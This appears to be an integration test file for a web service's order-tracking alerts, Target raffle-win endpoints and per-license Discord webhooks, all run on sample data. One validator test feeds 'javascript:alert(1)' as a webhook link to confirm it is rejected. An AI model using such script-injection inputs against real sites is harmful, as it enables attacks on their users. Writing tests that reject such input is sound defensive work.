  const trkUpdAt = (no) => (dbRows(`SELECT created_at FROM alerts WHERE order_no = '${no}' AND stage = 'update'`)[0] || {}).created_at;
  // A page 1.9.164+ asks with trk=1; one before gets none of an alert's tracking (it would read the empty ship-to as cleared).
  const alertsTrk = async (key, since = 0) => (await (await getAuth("/alerts?trk=1&since=" + since, key)).json()).alerts;
  let trkLast;
  await test("an order on an account given out brings its tracking numbers, cleaned, on every row of it; with none it brings no details", async () => {
    trkLast = Math.max(0, ...(await alertsOf(rosaKey)).map((a) => a.createdAt));
    const hooks = buyerHookPosts.length;
    assert.deepEqual(await trkPost([orderEvent({ account: rosaNew, orderNo: "trk-1", tracking: [] })]), { ok: true, sent: 1, already: 0, unknown: 0 });
    let got = await alertsOf(rosaKey, trkLast);
    assert.deepEqual(got.map((a) => [a.orderNo, a.stage, "tracking" in a]), [["TRK-1", "placed", false]], "none yet: no details");
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM alert_details WHERE order_no = 'TRK-1'")[0].n, 0);
    assert.deepEqual(await trkPost([orderEvent({ account: rosaNew, orderNo: "trk-1", stage: "shipped",
      tracking: [{ number: "1ZTRK0000000000001", carrier: "ups" }, { number: "not a number!", carrier: "ups" }, { number: "TBA0000000001", carrier: "rocket" }] })]), { ok: true, sent: 1, already: 0, unknown: 0 });
    got = await alertsTrk(rosaKey, trkLast);
    assert.deepEqual(got.map((a) => [a.stage, a.tracking]), [["placed", T1], ["shipped", T1], ["update", T1]], "every row of it, cleaned: numbers only, known carriers");
    const sh = got.find((a) => a.stage === "shipped");
    assert.deepEqual(["shipTo" in sh, "shipAddr" in sh, "dates" in sh, sh.profile, "account" in sh], [false, false, false, "Rosa A", false], "only the tracking: no ship-to, dates or account");
    assert.ok((await alertsOf(rosaKey, trkLast)).every((a) => !("tracking" in a) && !("shipTo" in a)), "a page before 1.9.164 (no trk=1) gets none of it");
    assert.deepEqual(dbRows("SELECT ship_to, ship_addr, dates FROM alert_details WHERE order_no = 'TRK-1'"), [{ ship_to: "", ship_addr: "", dates: "{}" }]);
    // The same numbers with a step sent before: nothing moves.
    const u0 = trkUpdAt("TRK-1");
    assert.deepEqual(await trkPost([orderEvent({ account: rosaNew, orderNo: "trk-1", stage: "shipped", tracking: T1 })]), { ok: true, sent: 0, already: 1, unknown: 0 });
    assert.equal(trkUpdAt("TRK-1"), u0);
    await new Promise((ok) => setTimeout(ok, 500));
    const posted = buyerHookPosts.slice(hooks);
    assert.equal(posted.length, 2, "her Discord gets the two steps, as before");
    assert.ok(posted.every((p) => !/1ZTRK|TBA0/.test(p.content)), "and no tracking there");
  });
  await test("only the tracking changed (trackOnly): the update row moves on, and no step is written, posted to Discord or written again once cleared", async () => {
    const hooks = buyerHookPosts.length, u0 = trkUpdAt("TRK-1");
    assert.deepEqual(await trkPost([orderEvent({ account: rosaNew, orderNo: "trk-1", stage: "shipped", tracking: T1, trackOnly: true })]), { ok: true, sent: 0, already: 1, unknown: 0 });
    assert.equal(trkUpdAt("TRK-1"), u0, "the same numbers: nothing moves");
    assert.deepEqual(await trkPost([orderEvent({ account: rosaNew, orderNo: "trk-1", stage: "delivered", tracking: T2, trackOnly: true })]), { ok: true, sent: 0, already: 1, unknown: 0 });
    assert.ok(trkUpdAt("TRK-1") > u0, "a second package moves the update row on");
    assert.deepEqual((await alertsTrk(rosaKey, u0)).map((a) => [a.stage, a.tracking]), [["update", T2]], "which the buyer reads after the rows she has");
    assert.deepEqual(trkSteps("TRK-1"), ["placed", "shipped"], "no step: not delivered");
    // Its steps cleared, as after ALERT_KEEP_MS: a tracking-only event never writes one again.
    sqlRun("DELETE FROM alerts WHERE order_no = 'TRK-1' AND stage <> 'update'");
    await trkPost([orderEvent({ account: rosaNew, orderNo: "trk-1", stage: "shipped", tracking: T1, trackOnly: true })]);
    assert.deepEqual(trkSteps("TRK-1"), []);
    assert.deepEqual((await alertsTrk(rosaKey, trkLast)).map((a) => [a.stage, a.tracking]), [["update", T1]], "the order's details still reach her");
    // Taken off: none kept.
    await trkPost([orderEvent({ account: rosaNew, orderNo: "trk-1", stage: "shipped", tracking: [], trackOnly: true })]);
    assert.deepEqual((await alertsTrk(rosaKey, trkLast)).map((a) => [a.stage, a.tracking]), [["update", []]]);
    // An order on an account given to no one, or from before it was given out, writes nothing.
    assert.deepEqual(await trkPost([orderEvent({ account: "nobody@example.com", orderNo: "trk-x", tracking: T1, trackOnly: true }),
      orderEvent({ account: rosaNew, orderNo: "trk-y", at: "2020-01-01", tracking: T1 })]), { ok: true, sent: 0, already: 0, unknown: 2 });
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM alert_details WHERE order_no IN ('TRK-X', 'TRK-Y')")[0].n, 0);
    await new Promise((ok) => setTimeout(ok, 400));
    assert.equal(buyerHookPosts.length, hooks, "nothing posted to her Discord");
  });
  await test("an alert's tracking keeps what Send to buyer sent with the order: its ship-to, address and dates; an event without tracking changes none", async () => {
    await share(ginaId, [shareEvent({ orderNo: "trk-s", stage: "shipped", dates: { shipped: today + "T15:00:00.000Z" } })]);
    const two = [{ number: "1ZWY0000000000002", carrier: "ups" }];
    assert.deepEqual(await trkPost([orderEvent({ orderNo: "trk-s", stage: "shipped", tracking: two })]), { ok: true, sent: 0, already: 1, unknown: 0 }, "the same order: Gina's account");
    const d = () => dbRows("SELECT ship_to, ship_addr, tracking, dates FROM alert_details WHERE order_no = 'TRK-S'")[0];
    assert.deepEqual(d(), { ship_to: "Sam Buyer", ship_addr: "1 Main St, Apt 2, Austin, TX 78701", tracking: JSON.stringify(two), dates: JSON.stringify({ shipped: today + "T15:00:00.000Z" }) });
    await trkPost([orderEvent({ orderNo: "trk-s", stage: "delivered" })]);
    assert.equal(d().tracking, JSON.stringify(two), "a FAFO before 1.9.164 sends none: the tracking stays");
    for (const got of [(await alertsOf(ginaKey)).filter((a) => a.orderNo === "TRK-S"), (await alertsTrk(ginaKey)).filter((a) => a.orderNo === "TRK-S")])
      assert.ok(got.length >= 3 && got.every((a) => JSON.stringify(a.tracking) === JSON.stringify(two) && a.shipTo === "Sam Buyer"), "every row of it, for any page: Send to buyer's");
  });
  await test("POST /alerts purges what it keeps 60 days after it was last written, as Send to buyer does", async () => {
    sqlRun(`UPDATE alert_details SET updated_at = updated_at - ${61 * 86400000} WHERE order_no = 'TRK-1'`);
    await trkPost([orderEvent({ account: rosaNew, orderNo: "trk-p", tracking: [] })]);
    await new Promise((ok) => setTimeout(ok, 400));
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM alert_details WHERE order_no = 'TRK-1'")[0].n, 0);
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM alert_details WHERE order_no = 'TRK-S'")[0].n, 1, "a newer one stays");
  });

  console.log("\nTarget drawing wins (page 1.9.167, desktop 16; kept apart from buyers, 1.9.168)");
  // The owner: "make a new tab before 'settings' labeled Target Raffle" and a Discord webhook of each license's own ("Everyone
  // sets their own"); then, 2026-12-08, "Keep Target Raffle separate from buyer's link accounts": no win goes to a buyer any more,
  // and the ones passed on before are taken back. Bob's FAFO sends order alerts (above), so it's the owner's, the one a page
  // 1.9.167 sent its wins from; Gina (ginaAcct) and Rosa (rosaNew) hold Target accounts, Frank holds none. Sample data only.
  let rafN = 0;
  const rafMail = () => crypto.randomUUID().replace(/-/g, "").slice(0, 24);
  // Each call a win of its own (its deadline a few ms from any other), unless the test gives the same one, as a page 1.9.167 sends it.
  const rafWin = (o) => ({ mail: rafMail(), account: ginaAcct.email.toUpperCase(), store: "target", product: "Sample Collection: Night",
    cut: false, wonAt: Date.now() - 1000, due: Date.now() + 5 * 3600e3 + rafN++, tz: "CT", pv: 1, ...o });
  // Through fetchOnce: the database reads between requests can leave wrangler's idle connections closed.
  const rafCall = async (method, path, key, body) => {
    const r = await fetchOnce(BASE + path, { method, cache: "no-store", headers: { ...(key ? { authorization: "Bearer " + key } : {}), "content-type": "application/json" },
      body: body === undefined ? undefined : typeof body === "string" ? body : JSON.stringify(body) });
    const text = await r.text();
    let parsed = null;
    try { parsed = JSON.parse(text); } catch {}
    return { status: r.status, cc: r.headers.get("cache-control"), body: parsed, text };
  };
  const rafPost = (wins, key = bobKey) => rafCall("POST", "/raffles", key, { wins });
  const rafGet = (key, since = 0) => rafCall("GET", "/raffles?since=" + since, key);
  const rafMine = (key, body) => rafCall("POST", "/raffles/mine", key, body);
  const rafHook = (key, url) => rafCall("PUT", "/raffles/webhook", key, { url });
  const rafHookGet = (key) => rafCall("GET", "/raffles/webhook", key);
  const rafTest = (key, body = {}) => rafCall("POST", "/raffles/webhook/test", key, body);
  // In each answer the counts are the tally of its results.
  const rafTally = (b, names, res) => {
    for (const k of names) assert.equal(b[k], res.filter((r) => r === k).length, k + ": " + JSON.stringify(res));
    assert.equal(names.reduce((s, k) => s + b[k], 0), res.length, "every result counted");
  };
  const mineTally = (b) => rafTally(b, ["posted", "already", "closed", "failed", "limit", "unknown", "bad"], [...b.res, ...b.passedRes]);
  const sha = async (s) => Array.from(new Uint8Array(await crypto.subtle.digest("SHA-256", new TextEncoder().encode(s))), (b) => b.toString(16).padStart(2, "0")).join("");
  const rafAcct = async (a) => (await sha("raffle:" + a.trim().toLowerCase())).slice(0, 24);
  const masked = (u) => u.replace(/[^/]+$/, (t) => String.fromCharCode(0x2022).repeat(8) + t.slice(-4));
  const rafHookUrl = (who, part = "") => `http://127.0.0.1:${DISCORD_PORT}/buyerhook/${part}987654321/tok_${who}_raffle_abcdefghijklmnopqrstuvwx`;
  const pause = (ms) => new Promise((ok) => setTimeout(ok, ms));
  const ginaHook = rafHookUrl("gina", "flaky/");   // answers 500 while buyerHookDown
  let gHash, gEmail;
  await test("Target drawing wins: only the order alerts' sender may send them; any license may ask; never cached", async () => {
    gHash = await keyHash(ginaKey); gEmail = ginaAcct.email.toLowerCase();
    for (const k of [frankKey, ginaKey]) {
      const r = await rafPost([rafWin()], k);
      assert.deepEqual([r.status, r.body, r.cc], [403, { error: "not the alert sender" }, "no-store"]);
    }
    const none = await rafPost([rafWin()], null);
    assert.deepEqual([none.status, none.body, none.cc], [401, { error: "license not recognized" }, "no-store"]);
    for (const k of [null, "PVLT-NOPE-NOPE-NOPE-NOPE"]) {
      const r = await rafGet(k);
      assert.deepEqual([r.status, r.body, r.cc], [401, { error: "license not recognized" }, "no-store"]);
    }
    for (const body of [{ wins: [] }, {}, { wins: "win" }, { wins: Array.from({ length: 201 }, () => rafWin()) }, "not json", "[1,2]"]) {
      const r = await rafCall("POST", "/raffles", bobKey, body);
      assert.deepEqual([r.status, r.body, r.cc], [400, { error: "wins" }, "no-store"], JSON.stringify(body).slice(0, 60));
    }
    const big = await rafCall("POST", "/raffles", bobKey, JSON.stringify({ wins: [rafWin()], pad: "x".repeat(300_001) }));
    assert.deepEqual([big.status, big.body, big.cc], [413, { error: "too large" }, "no-store"]);
    const g = await rafGet(ginaKey);
    assert.deepEqual([g.status, g.body.wins, g.cc], [200, [], "no-store"]);
    assert.ok(Math.abs(g.body.now - Date.now()) < 60e3);
    assert.ok(!/^\s*RAFFLE_PURGE_MS\s*=/m.test(readFileSync(join(root, "wrangler.toml"), "utf8")), "the purges' test setting isn't in wrangler.toml");
  });
  await test("POST /raffles (a page 1.9.167) keeps every win with the owner: each answers kept, nothing is written or posted, no one reads one", async () => {
    // Gina's own webhook for wins, set: still nothing of the owner's wins reaches it.
    assert.deepEqual((await rafHook(ginaKey, ginaHook)).body, { set: true, masked: masked(ginaHook) });
    const counts = () => dbRows(`SELECT (SELECT COUNT(*) FROM alerts) AS alerts, (SELECT COUNT(*) FROM billing_lines) AS bills,
      (SELECT COUNT(*) FROM raffle_wins) AS wins, (SELECT COUNT(*) FROM raffle_posts) AS posts`)[0];
    const c0 = counts(), posts0 = webhookPosts.length, hooks0 = buyerHookPosts.length;
    assert.equal(c0.wins, 0);
    // Gina's account, nobody's, the owner's own slot's, Rosa's, one 61 days old, and ones that aren't wins: all the same.
    const wins = [rafWin(), rafWin({ account: "nobody.sample@example.com" }), rafWin({ account: bobAcct.email }), rafWin({ account: rosaNew }),
      rafWin({ wonAt: Date.now() - 61 * 86400000, due: null }), rafWin({ product: "Sample Box for " + ginaAcct.email }), { mail: "x" }, null];
    const r = await rafPost(wins);
    assert.deepEqual([r.status, r.cc], [200, "no-store"], r.text);
    assert.deepEqual(r.body, { ok: true, kept: wins.length, res: wins.map(() => "kept"), to: wins.map(() => null) });
    assert.ok(!r.text.includes("@"), "never an account back");
    for (const k of [ginaKey, rosaKey, bobKey, frankKey]) assert.deepEqual((await rafGet(k)).body.wins, [], "none for anyone");
    // Sent again (another of the owner's computers on 1.9.167), and two requests at once: the same.
    assert.deepEqual((await rafPost([wins[0]])).body.res, ["kept"]);
    const [x, y] = await Promise.all([rafPost([rafWin()]), rafPost([rafWin()])]);
    assert.deepEqual([x.body.res, y.body.res], [["kept"], ["kept"]]);
    await pause(700);
    assert.deepEqual([counts(), webhookPosts.length, buyerHookPosts.length], [c0, posts0, hooks0], "nothing written, posted, claimed or billed");
  });
  await test("the wins kept for buyers before 2026-12-08 are taken back: GET /raffles serves none, and a request's purge deletes every row", async () => {
    const acct = await rafAcct(gEmail), now = Date.now();
    const row = (mail, wonAt, due) => `('${mail}', '${acct}', '${rafMail().slice(0, 20)}', '${gHash}', 'target', 'Gina T1', 'Sample Old Night', 0, ${wonAt}, ${due}, 'CT', 1, ${now})`;
    sqlRun(`INSERT INTO raffle_wins (mail, acct, wid, key_hash, store, profile, product, cut, won_at, due_at, tz, pv, created_at)
      VALUES ${row(rafMail(), now - 3600e3, now + 3600e3)}, ${row(rafMail(), now - 86400e3, "NULL")}, ${row(rafMail(), now - 30 * 86400e3, now - 29 * 86400e3)}`);
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM raffle_wins")[0].n, 3);
    const ids = dbRows("SELECT wid FROM raffle_wins").map((x) => x.wid);
    const g = await rafGet(ginaKey, 0);
    assert.deepEqual([g.status, g.body.wins, g.cc], [200, [], "no-store"], "not served, open or not");
    await pause(500);
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM raffle_wins")[0].n, 0, "the GET's purge deleted them all, whatever their age");
    // Her FAFO on 1.9.167 asking to post one to her own webhook: unknown, nothing posted.
    const h0 = buyerHookPosts.length;
    const m = await rafMine(ginaKey, { passed: [ids[0], "not-an-id"] });
    assert.deepEqual([m.status, m.body.res, m.body.passedRes], [200, [], ["unknown", "bad"]]);
    mineTally(m.body);
    assert.equal(buyerHookPosts.length, h0, "nothing posted");
  });
  await test("each license sets its own Discord webhook for its wins: Discord's links only, a test post first, never the link back", async () => {
    const u = rafHookUrl("frank");
    const g0 = await rafHookGet(frankKey);
    assert.deepEqual([g0.status, g0.body, g0.cc], [200, { set: false }, "no-store"]);
    for (const url of ["https://example.com/hook", "https://discord.com/api/webhooks/abc/def", "javascript:alert(1)", u + "x".repeat(300)]) {
      const r = await rafHook(frankKey, url);
      assert.deepEqual([r.status, r.body], [400, { error: "That isn't a Discord webhook link." }], url.slice(0, 40));
    }
    const dead = await rafHook(frankKey, u.replace("/buyerhook/", "/buyerhook/dead/"));
    assert.deepEqual([dead.status, dead.body], [400, { error: "Discord answered 404. Check the webhook link." }]);
    const before = buyerHookPosts.length;
    const ok = await rafHook(frankKey, u);
    assert.deepEqual([ok.status, ok.body, ok.cc], [200, { set: true, masked: masked(u) }, "no-store"]);
    assert.ok(ok.body.masked.endsWith(String.fromCharCode(0x2022).repeat(8) + "uvwx") && !ok.text.includes("tok_frank"), "no token but its last 4");
    assert.deepEqual(buyerHookPosts.slice(before).map((p) => [p.path, p.content]), [[new URL(u).pathname, "✅ FAFO will post your Target drawing wins here."]], "a test post first");
    const soon = await rafHook(frankKey, u);
    assert.deepEqual([soon.status, soon.body], [429, { error: "Wait a moment, then try again." }]);
    const g = await rafHookGet(frankKey);
    assert.equal(Object.keys(g.body).sort().join(), "lastError,lastOk,masked,posted,set,setAt");
    assert.deepEqual([g.body.set, g.body.posted, g.body.lastError, g.body.masked], [true, 0, null, masked(u)]);
    assert.ok(g.body.lastOk > 0 && g.body.setAt > 0 && !g.text.includes("tok_frank"), "never the link");
    assert.deepEqual((await rafCall("GET", "/alerts/webhook", frankKey)).body, { set: false }, "the order alerts' webhook is another");
    const off = await rafHook(frankKey, "");
    assert.deepEqual([off.status, off.body], [200, { set: false }]);
    assert.deepEqual((await rafHookGet(frankKey)).body, { set: false });
  });
  await test("Send test posts one sample win (to the link given, or the saved one), 10 a UTC day, and changes nothing the webhook keeps", async () => {
    const u = rafHookUrl("frank"), fh = await keyHash(frankKey);
    const none = await rafTest(frankKey);
    assert.deepEqual([none.status, none.body, none.cc], [400, { error: "Paste your Discord webhook link first." }, "no-store"]);
    const bad = await rafTest(frankKey, { url: "https://example.com/hook" });
    assert.deepEqual([bad.status, bad.body], [400, { error: "That isn't a Discord webhook link." }], "a link given is checked");
    const before = buyerHookPosts.length, t = Date.now();
    const one = await rafTest(frankKey, { url: u });
    assert.deepEqual([one.status, one.body, one.cc], [200, { ok: true }, "no-store"]);
    const got = buyerHookPosts.slice(before);
    assert.equal(got.length, 1);
    const { path, ...m } = got[0];
    assert.equal(path, new URL(u).pathname);
    const secs = Number((m.embeds[0].fields[2].value.match(/<t:(\d+):R>$/) || [])[1]);
    assert.ok(Math.abs(secs * 1000 - (t + 5 * 3600e3)) < 60e3, "due in 5 hours");
    const d = new Date(secs * 1000), narrow = new RegExp(String.fromCharCode(0x202f), "g");
    const when = d.toLocaleString("en-US", { timeZone: "America/Chicago", weekday: "short", month: "short", day: "numeric", hour: "numeric",
      ...(d.getUTCMinutes() ? { minute: "2-digit" } : {}) }).replace(narrow, " ") + " CT";
    assert.deepEqual(m, { username: "FAFO Raffle", avatar_url: "https://fafoaco.com/apple-touch-icon.png", allowed_mentions: { parse: [] },
      embeds: [{ title: "🎉 Target drawing won", color: 0xcc0000, fields: [{ name: "Product", value: "Sample product \\(a test from FAFO\\)" },
        { name: "Won by", value: "sam.sample@example.com" }, { name: "Buy by", value: `${when} · <t:${secs}:R>` }], footer: { text: "FAFO · Target Raffle" } }] },
      "the sample embed exactly, with no flags (which would hide it)");
    assert.deepEqual((await rafHookGet(frankKey)).body, { set: false }, "a link given isn't saved");
    // The saved link, with what the webhook keeps set to values of the test's own: Send test leaves them.
    assert.equal((await rafHook(frankKey, u)).status, 200);
    sqlRun(`UPDATE raffle_webhooks SET posted = 7, last_ok = 123, last_error = 'Discord answered 500' WHERE key_hash = '${fh}'`);
    assert.deepEqual((await rafTest(frankKey)).body, { ok: true });
    assert.equal(buyerHookPosts.at(-1).path, new URL(u).pathname);
    const dead = await rafTest(frankKey, { url: u.replace("/buyerhook/", "/buyerhook/dead/") });
    assert.deepEqual([dead.status, dead.body], [200, { ok: false, error: "Discord answered 404" }]);
    for (let i = 4; i <= 10; i++) assert.deepEqual((await rafTest(frankKey)).body, { ok: true }, "test " + i);
    const over = await rafTest(frankKey);
    assert.deepEqual([over.status, over.body, over.cc], [429, { error: "limit" }, "no-store"], "the 11th today");
    assert.deepEqual(dbRows(`SELECT posted, last_ok, last_error FROM raffle_webhooks WHERE key_hash = '${fh}'`), [{ posted: 7, last_ok: 123, last_error: "Discord answered 500" }]);
    assert.deepEqual(dbRows(`SELECT n FROM raffle_tests WHERE key_hash = '${fh}'`), [{ n: 10 }]);
  });
  await test("POST /raffles/mine posts a license's own open wins with their account, each once; a passed id (a page 1.9.167) is unknown", async () => {
    const own = (o) => ({ mail: rafMail(), account: "Pat.Sample@Example.com", product: "Sample Own Box", cut: false, wonAt: Date.now() - 3600e3,
      due: Date.now() + 5 * 3600e3 + rafN++, tz: "CT", ...o });
    // Rosa has no webhook for wins (her order alerts' one is another): everything off.
    const r0 = await rafMine(rosaKey, { wins: [own()], passed: ["0".repeat(20)] });
    assert.deepEqual([r0.status, r0.body, r0.cc], [200, { ok: true, off: true, res: ["off"], passedRes: ["off"] }, "no-store"]);
    for (const body of [{}, { wins: [], passed: [] }, { wins: "x" }, { passed: "x" }, { wins: Array.from({ length: 51 }, () => own()) }, { passed: Array.from({ length: 51 }, () => "0".repeat(20)) }]) {
      const r = await rafMine(ginaKey, body);
      assert.deepEqual([r.status, r.body], [400, { error: "wins" }], JSON.stringify(body).slice(0, 50));
    }
    assert.equal((await rafMine(null, { wins: [own()] })).status, 401);
    // Open wins: posted, one message, "Won by" the account.
    const before = buyerHookPosts.length;
    const a = own(), b = own({ product: "Sample Own Tin", due: null });
    const r1 = await rafMine(ginaKey, { wins: [a, b] });
    assert.deepEqual([r1.body.res, r1.body.passedRes], [["posted", "posted"], []]);
    mineTally(r1.body);
    const m = buyerHookPosts.slice(before);
    assert.equal(m.length, 1, "one message");
    assert.deepEqual(m[0].embeds.map((e) => e.fields.slice(0, 2).map((f) => f.value)), [["Sample Own Box", "pat.sample@example.com"], ["Sample Own Tin", "pat.sample@example.com"]]);
    assert.equal(m[0].embeds[1].fields[2].value, "No deadline found in the email");
    assert.deepEqual((await rafMine(ginaKey, { wins: [a, b] })).body.res, ["already", "already"]);
    // Two requests at once: one posts it; the other finds it posted (already), or still being posted (failed, so its next run
    // finds it posted).
    const c = own({ product: "Sample Own Pack" }), n0 = buyerHookPosts.length;
    const [x, y] = await Promise.all([rafMine(ginaKey, { wins: [c] }), rafMine(ginaKey, { wins: [c] })]);
    const xy = [x.body.res[0], y.body.res[0]].sort();
    assert.ok(xy[1] === "posted" && ["already", "failed"].includes(xy[0]), "two requests at once: posted once: " + xy);
    assert.equal(buyerHookPosts.length, n0 + 1);
    assert.deepEqual((await rafMine(ginaKey, { wins: [c] })).body.res, ["already"]);
    const closed = await rafMine(ginaKey, { wins: [own({ wonAt: Date.now() - 3 * 3600e3, due: Date.now() - 60e3 }), own({ due: null, wonAt: Date.now() - 3 * 86400000 }),
      own({ due: null, wonAt: Date.now() - 61 * 86400000 }), { mail: "x" }] });
    assert.deepEqual(closed.body.res, ["closed", "closed", "closed", "bad"], "the deadline passed, none and 3 days old, 61 days old; not a win");
    mineTally(closed.body);
    // Discord refusing it: failed, and the next run posts it.
    const d = own({ product: "Sample Own Bundle" });
    buyerHookDown = true;
    try {
      assert.deepEqual((await rafMine(ginaKey, { wins: [d] })).body.res, ["failed"]);
      assert.equal((await rafHookGet(ginaKey)).body.lastError, "Discord answered 500");
    } finally { buyerHookDown = false; }
    assert.deepEqual((await rafMine(ginaKey, { wins: [d] })).body.res, ["posted"]);
    assert.equal((await rafHookGet(ginaKey)).body.lastError, null);
    // Ids a page 1.9.167 had for wins passed on to it, with its own wins: the ids are unknown, the wins post. One of them is still in
    // raffle_wins, open, as between the deploy and the first purge (the worker before 2026-12-08 would post it): unknown all the
    // same, never posted, and the call's purge deletes it.
    const p0 = buyerHookPosts.length, e = own({ product: "Sample Own Mini Tin" }), keptWid = rafMail().slice(0, 20), tK = Date.now();
    sqlRun(`INSERT INTO raffle_wins (mail, acct, wid, key_hash, store, profile, product, cut, won_at, due_at, tz, pv, created_at)
      VALUES ('${rafMail()}', '${await rafAcct(gEmail)}', '${keptWid}', '${gHash}', 'target', 'Gina T1', 'Sample Kept Night', 0, ${tK - 3600e3}, ${tK + 3600e3}, 'CT', 1, ${tK})`);
    const p = await rafMine(ginaKey, { wins: [e], passed: [keptWid, "f".repeat(20), "not-an-id", 7] });
    assert.deepEqual([p.body.res, p.body.passedRes], [["posted"], ["unknown", "unknown", "bad", "bad"]]);
    mineTally(p.body);
    assert.deepEqual(buyerHookPosts.slice(p0).map((x) => x.embeds.map((em) => em.fields[0].value)), [["Sample Own Mini Tin"]], "only its own win");
    await pause(500);
    assert.equal(dbRows("SELECT COUNT(*) AS n FROM raffle_wins")[0].n, 0, "the call's purge deleted the kept row");
    // 200 posts a day: claims of the test's own leave room for one, so the second waits.
    const used = dbRows(`SELECT COUNT(*) AS n FROM raffle_posts WHERE key_hash = '${gHash}' AND posted_at > ${Date.now() - 86400000}`)[0].n;
    assert.equal(used, 5, "a, b, c, d and e");
    sqlRun(`INSERT INTO raffle_posts (key_hash, mail, acct, posted_at) VALUES ${Array.from({ length: 199 - used }, (_, i) => `('${gHash}', 'fill${i}', 'fill', ${Date.now()})`).join(", ")}`);
    try {
      const l = await rafMine(ginaKey, { wins: [own({ product: "Sample Own Last" }), own({ product: "Sample Own Over" })] });
      assert.deepEqual(l.body.res, ["posted", "limit"], "the 201st in a day");
      mineTally(l.body);
    } finally { sqlRun("DELETE FROM raffle_posts WHERE acct = 'fill'"); }
    // 10 embeds a message, in order.
    const twelve = Array.from({ length: 12 }, (_, i) => own({ product: "Sample Own Card " + (i + 1) })), t0 = buyerHookPosts.length;
    assert.deepEqual((await rafMine(ginaKey, { wins: twelve })).body.res, twelve.map(() => "posted"));
    assert.deepEqual(buyerHookPosts.slice(t0).map((x) => x.embeds.map((e) => e.fields[0].value)), [twelve.slice(0, 10).map((w) => w.product), twelve.slice(10).map((w) => w.product)]);
    assert.equal((await rafHookGet(ginaKey)).body.posted, 2 + 1 + 1 + 1 + 1 + 12, "every win posted, counted");
    assert.ok(!dbRows("SELECT * FROM raffle_posts").some((r) => Object.values(r).some((v) => /@/.test(String(v)))), "only hashes are kept");
  });
  // A claim in raffle_posts is a lease until Discord takes its message. A request stopped between the two (here a D1 error on
  // the write after message 1, which leaves what a cancelled request, or one cut off at waitUntil's 30 seconds, leaves) keeps
  // its claims unsent: while they're fresh another call answers "failed" (the page tries again), never "already", and once
  // they're 15 minutes old a call takes them over and posts them. Claims are aged by moving posted_at back.
  const RAF_LEASE_FAIL = "CREATE TRIGGER raf_lease_fail BEFORE UPDATE OF posted ON raffle_webhooks WHEN NEW.posted <> OLD.posted BEGIN SELECT RAISE(ABORT, 'test'); END";
  const rafIn = (wins) => `key_hash = '${gHash}' AND mail IN (${wins.map((w) => `'${w.mail}'`).join(", ")})`;
  const rafClaims = (wins) => dbRows(`SELECT COUNT(*) AS n, COUNT(sent) AS sent FROM raffle_posts WHERE ${rafIn(wins)}`)[0];
  const rafAge = (wins) => sqlRun(`UPDATE raffle_posts SET posted_at = posted_at - ${16 * 60000} WHERE ${rafIn(wins)} AND sent IS NULL`);
  const rafPosted = (from) => buyerHookPosts.slice(from).map((m) => m.embeds.map((e) => e.fields[0].value));
  const rafOwn = (product) => ({ mail: rafMail(), account: "Pat.Sample@Example.com", product, cut: false, wonAt: Date.now() - 3600e3,
    due: Date.now() + 5 * 3600e3 + rafN++, tz: "CT" });
  await test("POST /raffles/mine stopped after message 1 leaves its claims unsent: failed while they're fresh, never already, posted once stale", async () => {
    const wins = Array.from({ length: 12 }, (_, i) => rafOwn("Sample Lease Box " + (i + 1))), t0 = buyerHookPosts.length;
    sqlRun(RAF_LEASE_FAIL);
    let r;
    try { r = await rafMine(ginaKey, { wins }); } finally { await dropTriggerVerified("raf_lease_fail"); }
    assert.deepEqual([r.status, r.body, r.cc], [500, { error: "server error" }, "no-store"]);
    assert.deepEqual(rafPosted(t0), [wins.slice(0, 10).map((w) => w.product)], "message 1 went, message 2 never did");
    assert.deepEqual(rafClaims(wins), { n: 12, sent: 0 }, "12 claims, none sent: message 1's mark failed with the webhook's count");
    const again = await rafMine(ginaKey, { wins });
    assert.deepEqual(again.body.res, wins.map(() => "failed"), "fresh: failed, so the page tries again (11 and 12 never already)");
    mineTally(again.body);
    assert.equal(buyerHookPosts.length, t0 + 1, "nothing posted while they're held");
    rafAge(wins);
    const later = await rafMine(ginaKey, { wins });
    assert.deepEqual(later.body.res, wins.map(() => "posted"), "15 minutes on: taken over and posted");
    const got = new Set(rafPosted(t0).flat());
    assert.deepEqual(wins.filter((w) => !got.has(w.product)), [], "each of the 12 reached Discord at least once");
    assert.deepEqual(rafClaims(wins), { n: 12, sent: 12 });
    assert.deepEqual((await rafMine(ginaKey, { wins })).body.res, wins.map(() => "already"));
    assert.equal((await rafHookGet(ginaKey)).body.lastError, null);
  });
  await test("a call while Discord holds another's message answers failed for those wins, then already once it's posted; a win twice in one call posts once", async () => {
    const wins = Array.from({ length: 3 }, (_, i) => rafOwn("Sample Lease Tin " + (i + 1))), t0 = buyerHookPosts.length;
    let held, release;
    const holding = new Promise((ok) => { held = ok; }), until = new Promise((ok) => { release = ok; });
    buyerHookHold = { held, until };
    try {
      const first = rafMine(ginaKey, { wins });
      let timer;
      try { await Promise.race([holding, new Promise((_, no) => { timer = setTimeout(() => no(new Error("the stand-in never got message 1")), 15000); })]); }
      finally { clearTimeout(timer); }
      const second = await rafMine(ginaKey, { wins });
      assert.deepEqual(second.body.res, wins.map(() => "failed"), "being posted: failed (Discord may yet refuse it), not already");
      mineTally(second.body);
      release();
      assert.deepEqual((await first).body.res, wins.map(() => "posted"));
    } finally { buyerHookHold = null; release(); }
    assert.deepEqual(rafPosted(t0), [wins.map((w) => w.product)], "posted once");
    assert.deepEqual((await rafMine(ginaKey, { wins })).body.res, wins.map(() => "already"));
    const d = rafOwn("Sample Lease Mug"), t1 = buyerHookPosts.length;
    const two = await rafMine(ginaKey, { wins: [d, { ...d }] });
    assert.deepEqual(two.body.res, ["posted", "already"], "the same win twice: the first posts, the second is already");
    mineTally(two.body);
    assert.deepEqual(rafPosted(t1), [["Sample Lease Mug"]], "one embed");
  });
  // At 200 posts a day, a cut-off call's claims are among the day's 200 already, and taking one over adds no row: they're taken
  // over (whatever their place in the call), while a new win waits, and one posted before is already, not limit.
  await test("at 200 posts a day, a cut-off call's claims are taken over once stale; a new win waits; one posted is already", async () => {
    const used = dbRows(`SELECT COUNT(*) AS n FROM raffle_posts WHERE key_hash = '${gHash}' AND posted_at > ${Date.now() - 86400000}`)[0].n;
    assert.ok(used <= 188, "room for the test's own");
